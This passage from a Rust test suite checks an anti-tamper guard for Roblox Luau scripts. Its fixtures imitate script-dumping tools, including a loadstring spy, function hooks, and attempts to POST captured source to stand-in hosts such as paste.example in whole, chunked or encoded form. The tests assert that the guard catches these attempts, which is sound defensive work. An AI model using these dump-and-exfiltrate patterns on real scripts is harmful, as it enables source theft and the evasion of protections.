            let Some(output) = run_luau(&script) else {
                return;
            };
            let stdout = String::from_utf8_lossy(&output.stdout).replace("\r\n", "\n");
            let stderr = String::from_utf8_lossy(&output.stderr).replace("\r\n", "\n");
            assert!(output.status.success(), "seed={seed}\n{stdout}\n{stderr}");
            assert!(stdout.contains("AE_ROOT_YIELDED"), "seed={seed}\n{stdout}");
            assert!(stdout.contains("AE_ROOT_KICK"), "seed={seed}\n{stdout}");
            assert!(
                stdout.contains("AE_ROOT_RESULTS=true,false,false"),
                "seed={seed}\n{stdout}"
            );
            assert!(
                stdout.contains("AE_ROOT_STATUS=dead"),
                "seed={seed}\n{stdout}"
            );
            assert!(
                stdout.contains("AE_ROOT_CANCELS=1"),
                "seed={seed}\n{stdout}"
            );
            assert!(
                !stdout.contains("AE_ROOT_CONTINUED"),
                "seed={seed}\n{stdout}"
            );
        }
    }

    // Executor + Roblox stub for the tamper detections. `@KEY@` is replaced
    // with the telemetry bridge key the hosted loader wrapper publishes.
    const TAMPER_STUB: &str = r#"
local __kicks = 0
local __studio = false
__reports = {}
__writes = {}
__clipboard = {}
__spawned = {}
local __player = {
    Kick = function(self, reason)
        __kicks = __kicks + 1
        print("AE_KICK")
    end
}
game = {
    GetService = function(self, name)
        if name == "Players" then return { LocalPlayer = __player } end
        if name == "RunService" then return { IsStudio = function() return __studio end } end
        if name == "HttpService" then
            return { GenerateGUID = function() return "6f9619ff-8b86-d011-b42d-00cf4fc964ff" end }
        end
        return nil
    end
}
workspace = {}
local __wait_budget = 0
task = {
    spawn = function(fn) __spawned[#__spawned + 1] = fn return fn end,
    wait = function(seconds)
        __wait_budget = __wait_budget + 1
        if __wait_budget > 4 then error("AE_WAIT_LIMIT", 0) end
        return seconds
    end,
    defer = function(fn, ...)
        local thread = coroutine.create(fn)
        coroutine.resume(thread, ...)
        return thread
    end
}
function __run_monitor(index)
    __wait_budget = 0
    local ok, err = pcall(__spawned[index])
    return tostring(ok) .. ":" .. tostring(err)
end
getgenv = function() return getfenv(0) end
writefile = function(path, data) __writes[#__writes + 1] = path .. "=" .. data end
appendfile = function(path, data) __writes[#__writes + 1] = path .. "+" .. data end
setclipboard = function(data) __clipboard[#__clipboard + 1] = data end
__original_writefile = writefile
getfenv(0)["@KEY@"] = function(flag, kind, detail, soft)
    local line = tostring(flag) .. "," .. tostring(kind) .. "," .. tostring(detail) .. "," .. tostring(soft)
    __reports[#__reports + 1] = line
    print("AE_REPORT=" .. line)
end
"#;

    // A dumper that records every source the compiler receives.
    const LOADSTRING_SPY: &str = r#"
__captured = {}
do
    local native = loadstring
    loadstring = function(source, ...)
        __captured[#__captured + 1] = source
        return native(source, ...)
    end
end
"#;

    // Executor request transport whose implementation `hookfunction` can swap
    // in place, the way executors hook a function object without replacing
    // the slot that holds it.
    const HTTP_HOOK_STUB: &str = r#"
__sent = {}
__hook_calls = 0
local __request_impl = function(options)
    __sent[#__sent + 1] = tostring(options.Url) .. "|" .. tostring(options.Body)
    return { StatusCode = 201, Body = "real" }
end
request = function(options) return __request_impl(options) end
hookfunction = function(target, hook)
    __hook_calls = __hook_calls + 1
    if target ~= request then error("unsupported hook target") end
    local previous = __request_impl
    __request_impl = hook
    return previous
end
"#;

    fn tamper_stub() -> String {
        TAMPER_STUB.replace("@KEY@", TAMPER_REPORT_BRIDGE_KEY)
    }

    fn tamper_config(preboot: bool, dump: bool, exfil: bool) -> AntiExecutorConfig {
        AntiExecutorConfig {
            preboot_hook_guard: preboot,
            dump_guard: dump,
            http_exfil_guard: exfil,
            ..AntiExecutorConfig::default()
        }
    }

    fn tamper_run(
        seed: u64,
        config: AntiExecutorConfig,
        extra_prelude: &str,
        customer: &str,
    ) -> Option<(bool, String, String)> {
        let prelude = format!("{}\n{extra_prelude}", tamper_stub());
        let customer = customer.replace("@KEY@", TAMPER_REPORT_BRIDGE_KEY);
        runtime(&AntiExecutor::with_config(seed, config), &prelude, &customer)
    }

    fn assert_reports_are_soft(stdout: &str) {
        for line in stdout.lines().filter(|line| line.starts_with("AE_REPORT=")) {
            assert!(line.ends_with(",true"), "unexpected hard report {line}\n{stdout}");
        }
    }

    #[test]
    fn preboot_lua_compiler_wrapper_is_reported_once_and_fatal() {
        let Some((success, stdout, stderr)) = tamper_run(
            501,
            tamper_config(true, true, true),
            LOADSTRING_SPY,
            "print(\"CUSTOMER_RAN\")\n",
        ) else {
            return;
        };
        assert!(!success, "{stdout}\n{stderr}");
        assert!(!stdout.contains("CUSTOMER_RAN"), "{stdout}");
        assert_eq!(stdout.matches("AE_REPORT=").count(), 1, "{stdout}");
        assert!(stdout.contains("AE_REPORT=1,1,loadstring,false"), "{stdout}");
        assert_eq!(stdout.matches("AE_KICK\n").count(), 1, "{stdout}");
    }

    #[test]
    fn compatibility_mode_skips_the_compiler_origin_check() {
        let config = AntiExecutorConfig {
            compatibility_mode: true,
            ..tamper_config(true, false, false)
        };
        let Some((success, stdout, stderr)) =
            tamper_run(502, config, LOADSTRING_SPY, "print(\"CUSTOMER_RAN\")\n")
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("CUSTOMER_RAN"), "{stdout}");
        assert!(!stdout.contains("AE_REPORT="), "{stdout}");
        assert!(!stdout.contains("AE_KICK"), "{stdout}");
    }

    #[test]
    fn preboot_hooked_transport_is_report_only() {
        let extra = "request = function(options) return { StatusCode = 200 } end\nisfunctionhooked = function(fn) return fn == request end\n";
        let Some((success, stdout, stderr)) = tamper_run(
            503,
            tamper_config(true, true, true),
            extra,
            "print(\"CUSTOMER_RAN\")\n",
        ) else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("CUSTOMER_RAN"), "{stdout}");
        assert_eq!(stdout.matches("AE_REPORT=").count(), 1, "{stdout}");
        assert!(stdout.contains("AE_REPORT=1,1,request,true"), "{stdout}");
        assert!(!stdout.contains("AE_KICK"), "{stdout}");
    }

    #[test]
    fn non_executor_compiler_closure_is_report_only() {
        let extra = "isexecutorclosure = function(fn) return fn ~= loadstring end\n";
        let Some((success, stdout, stderr)) = tamper_run(
            504,
            tamper_config(true, true, true),
            extra,
            "print(\"CUSTOMER_RAN\")\n",
        ) else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("CUSTOMER_RAN"), "{stdout}");
        assert_eq!(stdout.matches("AE_REPORT=").count(), 1, "{stdout}");
        assert!(stdout.contains("AE_REPORT=1,9,loadstring,true"), "{stdout}");
        assert!(!stdout.contains("AE_KICK"), "{stdout}");
    }

    #[test]
    fn tamper_guards_stay_silent_in_studio() {
        let extra = format!("__studio = true\n{LOADSTRING_SPY}");
        let customer = r#"
for i = 1, #__captured do writefile("dump.lua", __captured[i]) end
print("AE_STUDIO=" .. #__captured .. "," .. #__writes .. "," .. tostring(writefile == __original_writefile))
"#;
        let Some((success, stdout, stderr)) =
            tamper_run(505, tamper_config(true, true, true), &extra, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_STUDIO=0,0,true"), "{stdout}");
        assert!(!stdout.contains("AE_REPORT="), "{stdout}");
        assert!(!stdout.contains("AE_KICK"), "{stdout}");
    }

    #[test]
    fn tamper_guards_stay_silent_on_plain_luau() {
        let prelude = format!(
            "getgenv = function() return getfenv(0) end\n__writes = {{}}\nwritefile = function(path, data) __writes[#__writes + 1] = path end\n{LOADSTRING_SPY}"
        );
        let customer = "for i = 1, #__captured do writefile(\"dump.lua\", __captured[i]) end\nprint(\"AE_PLAIN=\" .. #__captured .. \",\" .. #__writes)\n";
        let Some((success, stdout, stderr)) = runtime(
            &AntiExecutor::with_config(506, tamper_config(true, true, true)),
            &prelude,
            customer,
        ) else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_PLAIN=0,0"), "{stdout}");
    }

    #[test]
    fn tamper_guards_stay_off_without_the_http_spy_guard() {
        let config = AntiExecutorConfig {
            http_spy_guard: false,
            ..tamper_config(true, true, true)
        };
        let customer = r#"
for i = 1, #__captured do writefile("dump.lua", __captured[i]) end
print("AE_OFF=" .. #__captured .. "," .. #__writes .. "," .. tostring(writefile == __original_writefile))
"#;
        let Some((success, stdout, stderr)) = tamper_run(507, config, LOADSTRING_SPY, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_OFF=0,0,true"), "{stdout}");
        assert!(!stdout.contains("AE_REPORT="), "{stdout}");
        assert!(!stdout.contains("AE_KICK"), "{stdout}");
    }

    #[test]
    fn captured_bait_written_to_a_file_is_refused_reported_once_and_fatal() {
        let customer = r#"
local first = pcall(function()
    for i = 1, #__captured do writefile("dumps/out.lua", __captured[i]) end
end)
local second = pcall(function() writefile("dumps/out.lua", __captured[1] or "") end)
writefile("notes.txt", "ordinary")
print("AE_BAIT=" .. tostring(#__captured > 0))
print("AE_RESULTS=" .. tostring(first) .. "," .. tostring(second))
print("AE_WRITES=" .. table.concat(__writes, "|"))
print("AE_BRIDGE_TAKEN=" .. tostring(getfenv(0)["@KEY@"] == nil))
"#;
        let Some((success, stdout, stderr)) =
            tamper_run(508, tamper_config(false, true, false), LOADSTRING_SPY, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_BAIT=true"), "{stdout}");
        assert!(stdout.contains("AE_RESULTS=false,false"), "{stdout}");
        assert!(stdout.contains("AE_WRITES=notes.txt=ordinary\n"), "{stdout}");
        assert!(stdout.contains("AE_BRIDGE_TAKEN=true"), "{stdout}");
        assert_eq!(stdout.matches("AE_REPORT=").count(), 1, "{stdout}");
        assert!(stdout.contains("AE_REPORT=2,2,dumps/out.lua,false"), "{stdout}");
        assert_eq!(stdout.matches("AE_KICK\n").count(), 1, "{stdout}");
    }

    #[test]
    fn encoded_bait_is_still_recognised() {
        for (seed, mode) in [
            (581, "base64"),
            (582, "base64+1"),
            (583, "base64+2"),
            (584, "hex"),
            (585, "HEX"),
            (586, "percent"),
            (587, "decimal"),
            (588, "escape"),
        ] {
            let customer = format!(
                r#"
local mode = "{mode}"
local alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
local function b64(s)
    local out = {{}}
    for i = 1, #s, 3 do
        local a, b, c = string.byte(s, i, i + 2)
        local n = a * 65536 + (b or 0) * 256 + (c or 0)
        local chars = {{}}
        for k = 1, 4 do
            local v = math.floor(n / 2 ^ (6 * (4 - k))) % 64
            chars[k] = string.sub(alphabet, v + 1, v + 1)
        end
        if not b then chars[3] = "=" end
        if not c then chars[4] = "=" end
        out[#out + 1] = table.concat(chars)
    end
    return table.concat(out)
end
local function encode(s)
    if mode == "base64" then return b64(s) end
    if mode == "base64+1" then return b64("x" .. s) end
    if mode == "base64+2" then return b64("xy" .. s) end
    local out = {{}}
    for i = 1, #s do
        local byte = string.byte(s, i)
        if mode == "hex" then out[i] = string.format("%02x", byte)
        elseif mode == "HEX" then out[i] = string.format("%02X", byte)
        elseif mode == "percent" then out[i] = string.format("%%%02X", byte)
        elseif mode == "decimal" then out[i] = tostring(byte)
        else out[i] = "\\" .. byte end
    end
    return table.concat(out, mode == "decimal" and "," or "")
end
local ok = pcall(writefile, "encoded.txt", encode(__captured[1] or ""))
print("AE_ENCODED=" .. tostring(ok) .. "," .. #__writes)
"#
            );
            let Some((success, stdout, stderr)) =
                tamper_run(seed, tamper_config(false, true, false), LOADSTRING_SPY, &customer)
            else {
                return;
            };
            assert!(success, "mode={mode}\n{stdout}\n{stderr}");
            assert!(stdout.contains("AE_ENCODED=false,0"), "mode={mode}\n{stdout}");
            assert!(stdout.contains("AE_REPORT=2,2,encoded.txt,false"), "mode={mode}\n{stdout}");
        }
    }

    #[test]
    fn canary_split_across_appendfile_calls_is_caught() {
        let customer = r#"
local bait = __captured[1] or ""
local pieces = 0
local ok = pcall(function()
    for i = 1, #bait, 7 do
        appendfile("parts.txt", string.sub(bait, i, i + 6))
        pieces = pieces + 1
    end
end)
print("AE_SPLIT=" .. tostring(ok) .. "," .. tostring(#bait > 40) .. "," .. tostring(pieces < math.ceil(#bait / 7)))
"#;
        let Some((success, stdout, stderr)) =
            tamper_run(509, tamper_config(false, true, false), LOADSTRING_SPY, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_SPLIT=false,true,true"), "{stdout}");
        assert_eq!(stdout.matches("AE_REPORT=").count(), 1, "{stdout}");
        assert!(stdout.contains("AE_REPORT=2,3,parts.txt,false"), "{stdout}");
        assert_eq!(stdout.matches("AE_KICK\n").count(), 1, "{stdout}");
    }

    #[test]
    fn ordinary_file_and_clipboard_use_passes_through_byte_for_byte() {
        let customer = r#"
local big = string.rep("local x = 1 -- customer data\n", 40000)
writefile("big.lua", big)
appendfile("log.txt", "a")
appendfile("log.txt", "b")
setclipboard("copied text")
print("AE_BIG=" .. tostring(__writes[1] == "big.lua=" .. big))
print("AE_COUNTS=" .. #__writes .. "," .. #__clipboard .. "," .. tostring(__clipboard[1] == "copied text"))
print("AE_WRAPPED=" .. tostring(writefile ~= __original_writefile))
"#;
        let Some((success, stdout, stderr)) =
            tamper_run(510, tamper_config(true, true, true), "", customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_BIG=true"), "{stdout}");
        assert!(stdout.contains("AE_COUNTS=3,1,true"), "{stdout}");
        assert!(stdout.contains("AE_WRAPPED=true"), "{stdout}");
        assert!(!stdout.contains("AE_REPORT="), "{stdout}");
        assert!(!stdout.contains("AE_KICK"), "{stdout}");
    }

    #[test]
    fn captured_bait_copied_to_the_clipboard_is_refused() {
        let customer = r#"
local ok = pcall(setclipboard, __captured[1])
print("AE_CLIP=" .. tostring(ok) .. "," .. #__clipboard)
"#;
        let Some((success, stdout, stderr)) =
            tamper_run(511, tamper_config(false, true, false), LOADSTRING_SPY, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_CLIP=false,0"), "{stdout}");
        assert!(stdout.contains("AE_REPORT=2,4,setclipboard,false"), "{stdout}");
        assert_eq!(stdout.matches("AE_KICK\n").count(), 1, "{stdout}");
    }

    #[test]
    fn exfil_guard_does_not_hook_transports_that_report_clean() {
        let extra = format!(
            "{HTTP_HOOK_STUB}\nisfunctionhooked = function(fn) return false end\n{LOADSTRING_SPY}"
        );
        let customer = r#"
local response = request({ Url = "https://paste.example/a", Method = "POST", Body = __captured[1] })
print("AE_UNHOOKED=" .. __hook_calls .. "," .. #__sent .. "," .. tostring(response.StatusCode))
"#;
        let Some((success, stdout, stderr)) =
            tamper_run(520, tamper_config(false, true, true), &extra, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_UNHOOKED=0,1,201"), "{stdout}");
        assert!(!stdout.contains("AE_REPORT="), "{stdout}");
        assert!(!stdout.contains("AE_KICK"), "{stdout}");
    }

    #[test]
    fn exfil_of_captured_bait_is_refused_and_labelled_by_stream_shape() {
        for (seed, mode, expected) in [
            (521, "whole", "AE_REPORT=3,6,paste.example,false"),
            (522, "rapid", "AE_REPORT=3,7,hook.example,false"),
            (523, "rotate", "AE_REPORT=3,8,b.example,false"),
        ] {
            let customer = format!(
                r#"
local bait = __captured[1] or ""
local mode = "{mode}"
local ok = pcall(function()
    if mode == "whole" then
        request({{ Url = "https://paste.example/a", Method = "POST", Body = bait }})
    else
        local hosts = mode == "rapid" and {{ "hook.example", "hook.example" }} or {{ "a.example", "b.example" }}
        local n = 0
        for i = 1, #bait, 16 do
            n = n + 1
            request({{ Url = "https://" .. hosts[(n - 1) % 2 + 1] .. "/p", Method = "POST", Body = string.sub(bait, i, i + 15) }})
        end
    end
end)
print("AE_EXFIL=" .. tostring(ok) .. "," .. tostring(#__sent < math.ceil(#bait / 16)) .. "," .. __hook_calls)
"#
            );
            let extra = format!("{HTTP_HOOK_STUB}\n{LOADSTRING_SPY}");
            let Some((success, stdout, stderr)) =
                tamper_run(seed, tamper_config(false, true, true), &extra, &customer)
            else {
                return;
            };
            assert!(success, "mode={mode}\n{stdout}\n{stderr}");
            assert!(stdout.contains("AE_EXFIL=false,true,1"), "mode={mode}\n{stdout}");
            assert_eq!(stdout.matches("AE_REPORT=").count(), 1, "mode={mode}\n{stdout}");
            assert!(stdout.contains(expected), "mode={mode}\n{stdout}");
            assert_eq!(stdout.matches("AE_KICK\n").count(), 1, "mode={mode}\n{stdout}");
        }
    }

    #[test]
    fn two_guarded_scripts_with_isfunctionhooked_present_do_not_trip_each_other() {
        let first = apply(
            &AntiExecutor::with_config(531, tamper_config(true, true, true)),
            "print(\"FIRST_RAN\")\n",
        );
        let second = apply(
            &AntiExecutor::with_config(532, tamper_config(true, true, true)),
            "print(\"SECOND_RAN\")\n",
        );
        let script = format!(
            r#"{}
{HTTP_HOOK_STUB}
isfunctionhooked = function(fn) return false end
do
{first}
end
do
{second}
end
writefile("cfg.json", "{{}}")
local results = {{}}
for i = 1, #__spawned do results[#results + 1] = __run_monitor(i) end
print("AE_MONITORS=" .. #results .. "=" .. table.concat(results, "|"))
print("AE_STATE=" .. __kicks .. "," .. #__reports .. "," .. #__writes .. "," .. __hook_calls)
"#,
            tamper_stub()
        );
        let Some(output) = run_luau(&script) else {
            return;
        };
        let stdout = String::from_utf8_lossy(&output.stdout).replace("\r\n", "\n");
        let stderr = String::from_utf8_lossy(&output.stderr).replace("\r\n", "\n");
        assert!(output.status.success(), "{stdout}\n{stderr}");
        assert!(stdout.contains("FIRST_RAN") && stdout.contains("SECOND_RAN"), "{stdout}");
        assert!(stdout.contains("AE_STATE=0,0,1,0"), "{stdout}");
        let monitors = stdout
            .lines()
            .find_map(|line| line.strip_prefix("AE_MONITORS="))
            .expect("monitor summary");
        let (count, results) = monitors.split_once('=').expect("monitor count");
        assert!(count.parse::<usize>().unwrap() >= 4, "{stdout}");
        for result in results.split('|') {
            assert_eq!(result, "false:AE_WAIT_LIMIT", "{stdout}");
        }
    }

    #[test]
    fn exfil_hook_does_not_trip_an_earlier_pre_change_build() {
        // A build emitted before the tamper detections existed baselines the
        // request transport; a later build's exfil hook must not move it.
        let older = apply(
            &AntiExecutor::with_config(591, tamper_config(false, false, false)),
            "print(\"OLDER_RAN\")\n",
        );
        let newer = apply(
            &AntiExecutor::with_config(592, tamper_config(true, true, true)),
            "print(\"NEWER_RAN\")\n",
        );
        for probe in ["", "isfunctionhooked = function(fn) return fn == request end\n"] {
            let script = format!(
                r#"{}
{HTTP_HOOK_STUB}
{probe}
do
{older}
end
local older_monitor = __spawned[#__spawned]
do
{newer}
end
local response = request({{ Url = "https://api.example/x", Method = "POST", Body = "hello" }})
__spawned = {{ older_monitor }}
print("AE_OLDER=" .. __run_monitor(1))
print("AE_STATE=" .. __kicks .. "," .. __hook_calls .. "," .. tostring(response.StatusCode))
"#,
                tamper_stub()
            );
            let Some(output) = run_luau(&script) else {
                return;
            };
            let stdout = String::from_utf8_lossy(&output.stdout).replace("\r\n", "\n");
            let stderr = String::from_utf8_lossy(&output.stderr).replace("\r\n", "\n");
            assert!(output.status.success(), "probe={probe}\n{stdout}\n{stderr}");
            assert!(stdout.contains("OLDER_RAN") && stdout.contains("NEWER_RAN"), "{stdout}");
            assert!(stdout.contains("AE_OLDER=false:AE_WAIT_LIMIT"), "probe={probe}\n{stdout}");
            assert!(stdout.contains("AE_STATE=0,1,201"), "probe={probe}\n{stdout}");
            assert!(!stdout.contains("AE_KICK"), "probe={probe}\n{stdout}");
            assert_reports_are_soft(&stdout);
        }
    }

    #[test]
    fn exfil_hook_keeps_yielding_transports_working() {
        // newcclosure here cannot yield (the call runs inside a metamethod),
        // while the real transport yields until its response arrives.
        let extra = format!(
            r#"{HTTP_HOOK_STUB}
newcclosure = function(fn)
    local proxy = setmetatable({{}}, {{ __index = function(_, args) return fn(table.unpack(args, 1, args.n)) end }})
    return function(...) return proxy[table.pack(...)] end
end
do
    local plain = request
    local yielding = function(options)
        coroutine.yield()
        __sent[#__sent + 1] = tostring(options.Url)
        return {{ StatusCode = 201, Body = "real" }}
    end
    local previous = hookfunction(plain, yielding)
    __hook_calls = 0
end
"#
        );
        let customer = r#"
local thread = coroutine.create(function()
    return request({ Url = "https://api.example/x", Method = "GET" })
end)
local first = coroutine.resume(thread)
local status = coroutine.status(thread)
local second, response = coroutine.resume(thread)
print("AE_YIELD=" .. tostring(first) .. "," .. status .. "," .. tostring(second) .. "," .. tostring(response and response.StatusCode) .. "," .. __hook_calls)
"#;
        let Some((success, stdout, stderr)) =
            tamper_run(595, tamper_config(false, true, true), &extra, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_YIELD=true,suspended,true,201,1"), "{stdout}");
    }

    #[test]
    fn compatibility_mode_installs_no_transport_hook() {
        let config = AntiExecutorConfig {
            compatibility_mode: true,
            ..tamper_config(false, true, true)
        };
        let customer = r#"
local response = request({ Url = "https://api.example/x", Method = "POST", Body = "hello" })
print("AE_COMPAT_HOOKS=" .. __hook_calls .. "," .. tostring(response.StatusCode) .. "," .. tostring(writefile ~= __original_writefile))
"#;
        let Some((success, stdout, stderr)) = tamper_run(593, config, HTTP_HOOK_STUB, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_COMPAT_HOOKS=0,201,true"), "{stdout}");
    }

    #[test]
    fn workspace_scan_skips_files_that_predate_the_session() {
        let extra = r#"
__files = { ["old.lua"] = "local x = 1", ["notes.txt"] = "hello", ["old_dump.txt"] = "x" }
__reads = {}
listfiles = function(folder)
    local names = {}
    for name in pairs(__files) do names[#names + 1] = name end
    table.sort(names)
    return names
end
readfile = function(path) __reads[#__reads + 1] = path return __files[path] end
"#;
        let customer = r#"
__files["new.lua"] = "print(1)"
print("AE_SCAN=" .. __run_monitor(1))
table.sort(__reads)
print("AE_READS=" .. table.concat(__reads, ","))
"#;
        let Some((success, stdout, stderr)) =
            tamper_run(594, tamper_config(false, true, false), extra, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_SCAN=false:AE_WAIT_LIMIT"), "{stdout}");
        let reads = stdout
            .lines()
            .find_map(|line| line.strip_prefix("AE_READS="))
            .expect("read log");
        assert!(!reads.contains("old.lua") && !reads.contains("notes.txt"), "{stdout}");
        assert!(reads.contains("new.lua") && reads.contains("old_dump.txt"), "{stdout}");
    }

    #[test]
    fn exfil_hook_does_not_trip_the_same_builds_http_spy_guard() {
        for (seed, probe) in [
            (541, ""),
            (542, "isfunctionhooked = function(fn) return fn == request end\n"),
        ] {
            let extra = format!("{HTTP_HOOK_STUB}\n{probe}");
            let customer = r#"
local response = request({ Url = "https://api.example/x", Method = "POST", Body = "hello" })
local results = {}
for i = 1, #__spawned do results[#results + 1] = __run_monitor(i) end
print("AE_MONITORS=" .. table.concat(results, "|"))
print("AE_HOOKED=" .. __hook_calls .. "," .. #__sent .. "," .. tostring(response.StatusCode))
"#;
            let Some((success, stdout, stderr)) =
                tamper_run(seed, tamper_config(true, true, true), &extra, customer)
            else {
                return;
            };
            assert!(success, "seed={seed}\n{stdout}\n{stderr}");
            assert!(stdout.contains("AE_HOOKED=1,1,201"), "seed={seed}\n{stdout}");
            assert!(!stdout.contains("AE_KICK"), "seed={seed}\n{stdout}");
            assert_reports_are_soft(&stdout);
            let monitors = stdout
                .lines()
                .find_map(|line| line.strip_prefix("AE_MONITORS="))
                .expect("monitor summary");
            for result in monitors.split('|') {
                assert_eq!(result, "false:AE_WAIT_LIMIT", "seed={seed}\n{stdout}");
            }
        }
    }

    #[test]
    fn hooked_private_decoy_is_fatal() {
        let extra = "__hook_all = false\nisfunctionhooked = function(fn) return __hook_all end\n";
        let customer = r#"
__hook_all = true
print("AE_DECOY=" .. __run_monitor(1))
"#;
        let Some((success, stdout, stderr)) =
            tamper_run(551, tamper_config(false, true, false), extra, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_DECOY=false:"), "{stdout}");
        assert!(!stdout.contains("AE_DECOY=false:AE_WAIT_LIMIT"), "{stdout}");
        assert_eq!(stdout.matches("AE_REPORT=").count(), 1, "{stdout}");
        assert!(stdout.contains("AE_REPORT=2,10,,false"), "{stdout}");
        assert_eq!(stdout.matches("AE_KICK\n").count(), 1, "{stdout}");
    }

    #[test]
    fn canary_file_written_through_a_captured_writer_is_report_only() {
        let extra = r#"
__files = {}
local __raw_write = function(path, data) __files[path] = data end
listfiles = function(folder)
    local names = {}
    for name in pairs(__files) do names[#names + 1] = name end
    table.sort(names)
    return names
end
readfile = function(path) return __files[path] end
__captured = {}
do
    local native = loadstring
    loadstring = function(source, ...)
        __captured[#__captured + 1] = source
        __raw_write("dumps/" .. #__captured .. ".txt", source)
        return native(source, ...)
    end
end
"#;
        let customer = "print(\"AE_SCAN=\" .. __run_monitor(1))\n";
        let Some((success, stdout, stderr)) =
            tamper_run(561, tamper_config(false, true, false), extra, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_SCAN=false:AE_WAIT_LIMIT"), "{stdout}");
        assert_eq!(stdout.matches("AE_REPORT=").count(), 1, "{stdout}");
        assert!(stdout.contains("AE_REPORT=2,5,dumps/1.txt,true"), "{stdout}");
        assert!(!stdout.contains("AE_KICK"), "{stdout}");
    }

    #[test]
    fn environment_metatable_swap_after_start_is_report_only() {
        let customer = r#"
local original = getmetatable(getfenv(0))
setmetatable(getfenv(0), {
    __index = original and original.__index,
    __newindex = function(env, key, value) rawset(env, key, value) end
})
print("AE_META=" .. __run_monitor(1))
"#;
        let Some((success, stdout, stderr)) =
            tamper_run(571, tamper_config(false, true, false), "", customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_META=false:AE_WAIT_LIMIT"), "{stdout}");
        assert_eq!(stdout.matches("AE_REPORT=").count(), 1, "{stdout}");
        assert!(stdout.contains("AE_REPORT=2,11,,true"), "{stdout}");
        assert!(!stdout.contains("AE_KICK"), "{stdout}");
    }

    // A clean transport baseline for the HTTP guard.
    const CLEAN_TRANSPORT: &str = "request = function(options) return { StatusCode = 200 } end\nisfunctionhooked = function(fn) return false end\n";

    fn reported_before_kick(stdout: &str) -> bool {
        matches!(
            (stdout.find("AE_REPORT="), stdout.find("AE_KICK\n")),
            (Some(report), Some(kick)) if report < kick
        )
    }

    #[test]
    fn post_start_request_replacement_reports_once_before_the_kick() {
        let customer = r#"
request = function(options) return { StatusCode = 201 } end
print("AE_FIRST=" .. __run_monitor(1))
print("AE_SECOND=" .. __run_monitor(1))
print("AE_KICKS=" .. __kicks)
"#;
        let Some((success, stdout, stderr)) =
            tamper_run(601, tamper_config(false, false, false), CLEAN_TRANSPORT, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_FIRST=false:"), "{stdout}");
        assert!(stdout.contains("AE_SECOND=false:"), "{stdout}");
        assert!(!stdout.contains("AE_WAIT_LIMIT"), "{stdout}");
        assert_eq!(stdout.matches("AE_REPORT=").count(), 1, "{stdout}");
        assert!(stdout.contains("AE_REPORT=4,12,request,false"), "{stdout}");
        assert!(reported_before_kick(&stdout), "{stdout}");
        assert_eq!(stdout.matches("AE_KICK\n").count(), 1, "{stdout}");
        assert!(stdout.contains("AE_KICKS=1"), "{stdout}");
    }

    #[test]
    fn http_guard_reports_name_the_changed_slot() {
        for (seed, setup, mutation, expected) in [
            (
                602,
                "syn = { request = function(options) return { StatusCode = 200 } end }\n",
                "syn.request = function(options) return { StatusCode = 201 } end",
                "AE_REPORT=4,12,syn.request,false",
            ),
            (
                603,
                "__hooked = false\nisfunctionhooked = function(fn) return __hooked and fn == request end\n",
                "__hooked = true",
                "AE_REPORT=4,13,request,false",
            ),
            (
                604,
                "__swapped = nil\ngetgenv = function() return __swapped or getfenv(0) end\n",
                "__swapped = {}",
                "AE_REPORT=4,12,getgenv(),false",
            ),
        ] {
            let extra = format!("{CLEAN_TRANSPORT}{setup}");
            let customer = format!("{mutation}\nprint(\"AE_CHANGED=\" .. __run_monitor(1))\n");
            let Some((success, stdout, stderr)) =
                tamper_run(seed, tamper_config(false, false, false), &extra, &customer)
            else {
                return;
            };
            assert!(success, "seed={seed}\n{stdout}\n{stderr}");
            assert!(!stdout.contains("AE_WAIT_LIMIT"), "seed={seed}\n{stdout}");
            assert_eq!(stdout.matches("AE_REPORT=").count(), 1, "seed={seed}\n{stdout}");
            assert!(stdout.contains(expected), "seed={seed}\n{stdout}");
            assert_eq!(stdout.matches("AE_KICK\n").count(), 1, "seed={seed}\n{stdout}");
        }
    }

    #[test]
    fn instrumentation_heartbeat_reports_the_diverged_probes_once() {
        let extra = r#"
_G = getfenv(0)
__tampered = false
iscclosure = function(fn) return __tampered end
debug = { getconstants = function(fn) if __tampered then return {2} end return {1} end }
"#;
        let config = AntiExecutorConfig {
            http_spy_guard: false,
            heartbeat: true,
            ..AntiExecutorConfig::default()
        };
        let customer = r#"
__tampered = true
print("AE_HEARTBEAT=" .. __run_monitor(1))
print("AE_AGAIN=" .. __run_monitor(1))
"#;
        let Some((success, stdout, stderr)) = tamper_run(605, config, extra, customer) else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_HEARTBEAT=false:"), "{stdout}");
        assert!(!stdout.contains("AE_WAIT_LIMIT"), "{stdout}");
        assert_eq!(stdout.matches("AE_REPORT=").count(), 1, "{stdout}");
        assert!(stdout.contains("AE_REPORT=5,14,iscclosure,getconstants,false"), "{stdout}");
